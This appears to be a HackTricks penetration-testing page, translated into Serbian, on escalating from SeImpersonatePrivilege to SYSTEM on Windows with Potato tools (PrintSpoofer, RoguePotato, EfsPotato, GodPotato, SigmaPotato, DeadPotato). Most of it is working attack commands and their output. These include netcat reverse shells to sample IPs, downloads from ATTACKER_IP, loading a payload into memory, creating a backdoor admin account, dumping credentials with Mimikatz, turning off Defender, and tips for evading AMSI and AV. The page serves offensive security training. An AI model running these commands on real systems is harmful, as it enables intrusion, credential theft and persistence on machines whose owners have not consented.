# RoguePotato, PrintSpoofer, SharpEfsPotato, GodPotato

{{#include ../../banners/hacktricks-training.md}}

> [!WARNING]
> **JuicyPotato не ради на Windows Server 2019 и Windows 10, верзија 1809 и новијим.** Међутим, [**PrintSpoofer**](https://github.com/itm4n/PrintSpoofer), [**RoguePotato**](https://github.com/antonioCoco/RoguePotato), [**SharpEfsPotato**](https://github.com/bugch3ck/SharpEfsPotato), [**GodPotato**](https://github.com/BeichenDream/GodPotato), [**EfsPotato**](https://github.com/zcgonvh/EfsPotato), [**DCOMPotato**](https://github.com/zcgonvh/DCOMPotato) се могу користити за **искоришћавање истих привилегија и стицање приступа на нивоу `NT AUTHORITY\SYSTEM`** . Ова [објава на блогу](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/) детаљно описује алатку `PrintSpoofer`, која се може користити за злоупотребу привилегија имперсонације на рачунарима са Windows 10 и Server 2019, где JuicyPotato више не ради.<sup>[[1]](#references)[[2]](#references)[[3]](#references)[[4]](#references)[[5]](#references)[[6]](#references)[[7]](#references)</sup>

> [!TIP]
> Савремена алтернатива која се често одржава током 2024–2025. године је SigmaPotato (форк алатке GodPotato), који додаје коришћење рефлексије у меморији/.NET окружењу и ширу подршку за оперативне системе. У наставку погледајте кратко упутство за употребу и репозиторијум у одељку „Референце”.

Повезане странице за контекст и ручне технике:

{{#ref}}
seimpersonate-from-high-to-system.md
{{#endref}}

{{#ref}}
from-high-integrity-to-system-with-name-pipes.md
{{#endref}}

{{#ref}}
privilege-escalation-abusing-tokens.md
{{#endref}}

## <span class="translation-source-anchor" id="requirements-and-common-gotchas"></span>Предуслови и уобичајене замке

Све следеће технике ослањају се на злоупотребу привилеговане услуге која подржава имперсонацију, из контекста који има једну од ових привилегија:

- SeImpersonatePrivilege (најчешћа) или SeAssignPrimaryTokenPrivilege
- Висок ниво интегритета није потребан ако токен већ има SeImpersonatePrivilege (што је уобичајено за многе сервисне налоге, као што су IIS AppPool, MSSQL итд.)

Брза провера привилегија:

```cmd
whoami /priv | findstr /i impersonate
```

Napomene za rad:

- Ако се ваша командна линија покреће са ограниченим токеном без привилегије SeImpersonatePrivilege (што је у неким контекстима уобичајено за Local Service/Network Service), вратите подразумеване привилегије налога помоћу алатке FullPowers, а затим покрените Potato. Пример: `FullPowers.exe -c "cmd /c whoami /priv" -z`<sup>[[10]](#references)[[11]](#references)</sup>
- Токен процеса може имати мање привилегија од другог токена за исти сервисни налог или сесију пријаве. У неким конфигурацијама, клијент именоване цеви у истој сесији може открити други токен са привилегијом SeImpersonatePrivilege, али конфигурисани `RequiredPrivileges` услуге и излаз команде `whoami /priv` описују различите ствари и не доказују да је такав токен доступан. Проверите стварни токен пре него што размотрите пут имперсонације.
- PrintSpoofer захтева да услуга Print Spooler буде покренута и доступна преко локалне RPC крајње тачке (spoolss). У ојачаним окружењима где је услуга Spooler онемогућена након PrintNightmare-а, предност дајте алаткама RoguePotato/GodPotato/DCOMPotato/EfsPotato.
- RoguePotato захтева OXID разрешивач доступан на TCP/135. Ако је одлазни саобраћај блокиран, користите преусмеривач/прослеђивач портова (погледајте пример у наставку). Проверите заставице које подржава верзија коју користите.
- EfsPotato/SharpEfsPotato злоупотребљавају MS-EFSR; ако је једна цев блокирана, испробајте алтернативне цеви (lsarpc, efsrpc, samr, lsass, netlogon).
- Грешка 0x6d3 током RpcBindingSetAuthInfo обично указује на непознату или неподржану RPC услугу за аутентификацију; испробајте другу цев/транспорт или проверите да ли је циљна услуга покренута.
- „Кухињски” форкови попут DeadPotato обједињују додатне модуле корисног терета (Mimikatz/SharpHound/искључен Defender) који приступају диску; очекујте веће шансе за откривање од стране EDR-а у поређењу са основним, мањим верзијама.

## <span class="translation-source-anchor" id="quick-demo"></span>Брзи демо

### PrintSpoofer

```bash
c:\PrintSpoofer.exe -c "c:\tools\nc.exe 10.10.10.10 443 -e cmd"

--------------------------------------------------------------------------------

[+] Found privilege: SeImpersonatePrivilege

[+] Named pipe listening...

[+] CreateProcessAsUser() OK

NULL

```

Notes:
- Можете да употребите -i да покренете интерактивни процес у тренутној конзоли или -c да покренете једнолинијску команду.
- Захтева услугу Spooler. Ако је онемогућена, ово неће успети.

### RoguePotato

```bash
c:\RoguePotato.exe -r 10.10.10.10 -e "cmd.exe /c whoami" -l 9999
```

У [упутству за коришћење у изворном пројекту](https://github.com/antonioCoco/RoguePotato#usage), `-e` задаје команду, `-l` бира порт локалног разрешивача, а опциони `-c` бира CLSID. Ако COM активација покрене услугу чија је путања до извршне датотеке већ измењена, та услуга може самостално да изврши измењену команду, независно од имперсонације токена; проверите конфигурацију услуге пре него што уочено извршавање у контексту SYSTEM припишете овој техници.

Ако је излазни порт 135 блокиран, преусмерите OXID разрешивач преко socat-а на свом преусмеривачу:<sup>[[9]](#references)</sup>

```bash
# On attacker redirector (must listen on TCP/135 and forward to victim:9999)
socat tcp-listen:135,reuseaddr,fork tcp:VICTIM_IP:9999

# On victim, run RoguePotato with local resolver on 9999 and -r pointing to the redirector IP
RoguePotato.exe -r REDIRECTOR_IP -e "cmd.exe /c whoami" -l 9999
```

### PrintNotifyPotato

PrintNotifyPotato је новији примитив за злоупотребу COM-а, објављен крајем 2022. године, који циља услугу **PrintNotify** уместо услуга Spooler/BITS. Бинарна датотека инстанцира COM сервер PrintNotify, убацује лажни `IUnknown`, а затим покреће привилеговани повратни позив преко `CreatePointerMoniker`. Када се услуга PrintNotify (која ради као **SYSTEM**) повеже назад, процес дуплира враћени токен и покреће задати корисни терет са пуним привилегијама.<sup>[[13]](#references)</sup>

Кључне оперативне напомене:

* Ради на Windows 10/11 и Windows Server 2012–2022 ако је инсталирана услуга Print Workflow/PrintNotify (присутна је чак и када је застарела услуга Spooler онемогућена након PrintNightmare-а).
* Захтева да контекст позива има привилегију **SeImpersonatePrivilege** (типично за IIS APPPOOL, MSSQL и налоге услуга са планираним задацима).
* Прихвата директну команду или интерактивни режим, тако да можете остати унутар оригиналне конзоле. Пример:

  ```cmd
  PrintNotifyPotato.exe cmd /c "powershell -ep bypass -File C:\ProgramData\stage.ps1"
  PrintNotifyPotato.exe whoami
  ```

* Пошто се у потпуности заснива на COM-у, нису потребни слушаоци именованих цеви нити спољни преусмеривачи, што га чини директном заменом на хостовима на којима Defender блокира RPC повезивање алатке RoguePotato.

Оператери попут Ink Dragon-а покрећу PrintNotifyPotato одмах након стицања RCE-а путем ViewState-а на SharePoint-у, како би прешли са радног процеса `w3wp.exe` на SYSTEM пре инсталирања ShadowPad-а.<sup>[[14]](#references)</sup>

### SharpEfsPotato

```bash
> SharpEfsPotato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "whoami | Set-Content C:\temp\w.log"
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/c56e1f1f-f91c-4435-85df-6e158f68acd2/\c56e1f1f-f91c-4435-85df-6e158f68acd2\c56e1f1f-f91c-4435-85df-6e158f68acd2
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

C:\temp>type C:\temp\w.log
nt authority\system
```

### EfsPotato

```bash
> EfsPotato.exe "whoami"
Exploit for EfsPotato(MS-EFSR EfsRpcEncryptFileSrv with SeImpersonatePrivilege local privalege escalation vulnerability).
Part of GMH's fuck Tools, Code By zcgonvh.
CVE-2021-36942 patch bypass (EfsRpcEncryptFileSrv method) + alternative pipes support by Pablo Martinez (@xassiz) [www.blackarrow.net]

[+] Current user: NT Service\MSSQLSERVER
[+] Pipe: \pipe\lsarpc
[!] binding ok (handle=aeee30)
[+] Get Token: 888
[!] process with pid: 3696 created.
==============================
[x] EfsRpcEncryptFileSrv failed: 1818

nt authority\system
```

Савет: Ако једна цев не ради или је EDR блокира, испробајте друге подржане цеви:

```text
EfsPotato <cmd> [pipe]
  pipe -> lsarpc|efsrpc|samr|lsass|netlogon (default=lsarpc)
```

### GodPotato

```bash
> GodPotato -cmd "cmd /c whoami"
# You can achieve a reverse shell like this.
> GodPotato -cmd "nc -t -e C:\Windows\System32\cmd.exe 192.168.1.102 2012"
```

Notes:
- Ради на верзијама Windows 8/8.1–11 и Server 2012–2022 када је доступна привилегија SeImpersonatePrivilege.
- Преузмите бинарну датотеку која одговара инсталираном окружењу за извршавање (нпр. `GodPotato-NET4.exe` на новијем Server 2022).
- Ako je vaš početni način izvršavanja veb-školjka/UI sa kratkim vremenskim ograničenjima, postavite korisni teret kao skriptu i zatražite od GodPotato-a da je pokrene umesto duge ugrađene komande.<sup>[[12]](#references)</sup>

Brzi obrazac za postavljanje iz IIS veb-korenog direktorijuma sa dozvolom za upis:

```powershell
iwr http://ATTACKER_IP/GodPotato-NET4.exe -OutFile gp.exe
iwr http://ATTACKER_IP/shell.ps1 -OutFile shell.ps1  # contains your revshell
./gp.exe -cmd "powershell -ep bypass C:\inetpub\wwwroot\shell.ps1"
```

### DCOMPotato

![slika](https://github.com/user-attachments/assets/a3153095-e298-4a4b-ab23-b55513b60caa)

DCOMPotato nudi dve varijante za DCOM objekte servisa koji podrazumevano koriste RPC_C_IMP_LEVEL_IMPERSONATE. Napravite binarne datoteke ili upotrebite priložene, pa pokrenite komandu:

```cmd
# PrinterNotify variant
PrinterNotifyPotato.exe "cmd /c whoami"

# McpManagementService variant (Server 2022 also)
McpManagementPotato.exe "cmd /c whoami"
```

### <span class="translation-source-anchor" id="sigmapotato-updated-godpotato-fork"></span>SigmaPotato (ažurirana grana GodPotato-a)

SigmaPotato donosi savremene pogodnosti, kao što su izvršavanje u memoriji putem .NET refleksije i pomoćna funkcija za PowerShell obrnutu ljusku.<sup>[[8]](#references)</sup>

```powershell
# Load and execute from memory (no disk touch)
[System.Reflection.Assembly]::Load((New-Object System.Net.WebClient).DownloadData("http://ATTACKER_IP/SigmaPotato.exe"))
[SigmaPotato]::Main("cmd /c whoami")

# Or ask it to spawn a PS reverse shell
[SigmaPotato]::Main(@("--revshell","ATTACKER_IP","4444"))
```

Dodatne pogodnosti u verzijama iz 2024–2025. (v1.2.x):
- Ugrađena opcija za obrnutu ljusku `--revshell` i uklonjen limit od 1024 znaka za PowerShell, pa možete odjednom pokrenuti duge korisne terete koji zaobilaze AMSI.
- Sintaksa prilagođena refleksiji (`[SigmaPotato]::Main()`), kao i osnovni trik za izbegavanje AV detekcije pomoću `VirtualAllocExNuma()` koji zbunjuje jednostavne heuristike.
- Zaseban `SigmaPotatoCore.exe`, kompajliran za .NET 2.0, za okruženja PowerShell Core.

### <span class="translation-source-anchor" id="deadpotato-2024-godpotato-rework-with-modules"></span>DeadPotato (prerada GodPotato-a iz 2024. sa modulima)

DeadPotato zadržava GodPotato-ov lanac OXID/DCOM lažnog predstavljanja, ali uključuje pomoćne funkcije za posteksploataciju, tako da operateri mogu odmah da preuzmu SYSTEM nalog i sprovedu perzistenciju/prikupljanje podataka bez dodatnih alata.<sup>[[15]](#references)</sup>

Uobičajeni moduli (za sve je potreban SeImpersonatePrivilege):

- `-cmd "<cmd>"` — pokretanje proizvoljne komande kao SYSTEM.
- `-rev <ip:port>` — brza obrnuta ljuska.
- `-newadmin user:pass` — kreiranje lokalnog administratorskog naloga radi perzistencije.
- `-mimi sam|lsa|all` — preuzimanje i pokretanje programa Mimikatz radi izvlačenja akreditiva (ostavlja tragove na disku i upadljivo je).
- `-sharphound` — pokretanje prikupljanja podataka pomoću SharpHound-a kao SYSTEM.
- `-defender off` — isključivanje Defenderove zaštite u realnom vremenu (veoma upadljivo).

Primeri jednolinijskih komandi:

```cmd
# Blind reverse shell
DeadPotato.exe -rev 10.10.14.7:4444

# Drop an admin for later login
DeadPotato.exe -newadmin pwned:P@ssw0rd!

# Run SharpHound immediately after priv-esc
DeadPotato.exe -sharphound
```

Pošto dolazi sa dodatnim binarnim datotekama, očekujte veći broj AV/EDR upozorenja; kada je prikrivenost važna, koristite jednostavniji GodPotato/SigmaPotato.

## <span class="translation-source-anchor" id="references"></span>Literatura

- [1] [PrintSpoofer – Zloupotreba privilegija za lažno predstavljanje u operativnom sistemu Windows 10 i Server 2019](https://itm4n.github.io/printspoofer-abusing-impersonate-privileges/)
- [2] [itm4n/PrintSpoofer](https://github.com/itm4n/PrintSpoofer)
- [3] [antonioCoco/RoguePotato](https://github.com/antonioCoco/RoguePotato)
- [4] [bugch3ck/SharpEfsPotato](https://github.com/bugch3ck/SharpEfsPotato)
- [5] [BeichenDream/GodPotato](https://github.com/BeichenDream/GodPotato)
- [6] [zcgonvh/EfsPotato](https://github.com/zcgonvh/EfsPotato)
- [7] [zcgonvh/DCOMPotato](https://github.com/zcgonvh/DCOMPotato)
- [8] [tylerdotrar/SigmaPotato](https://github.com/tylerdotrar/SigmaPotato)
- [9] [Нема више JuicyPotato? Стара прича, добродошао RoguePotato](https://decoder.cloud/2020/05/11/no-more-juicypotato-old-story-welcome-roguepotato/)
- [10] [FullPowers – враћање подразумеваних привилегија токена за сервисне налоге](https://github.com/itm4n/FullPowers)
- [11] [HTB: Media — цурење NTLM-а преко WMP-а → NTFS junction до веб-корена омогућава RCE → FullPowers + GodPotato до SYSTEM-а](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [12] [HTB: Job — макро LibreOffice-а → IIS веб-љуска → GodPotato до SYSTEM-а](https://0xdf.gitlab.io/2026/01/26/htb-job.html)
- [13] [BeichenDream/PrintNotifyPotato](https://github.com/BeichenDream/PrintNotifyPotato)
- [14] [Check Point Research – Унутар Ink Dragon-а: откривање мреже за прослеђивање и унутрашњег функционисања прикривене офанзивне операције](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [15] [DeadPotato – прерада GodPotato-а са уграђеним пост-експлоатационим модулима](https://github.com/lypd0/DeadPotato)

{{#include ../../banners/hacktricks-training.md}}
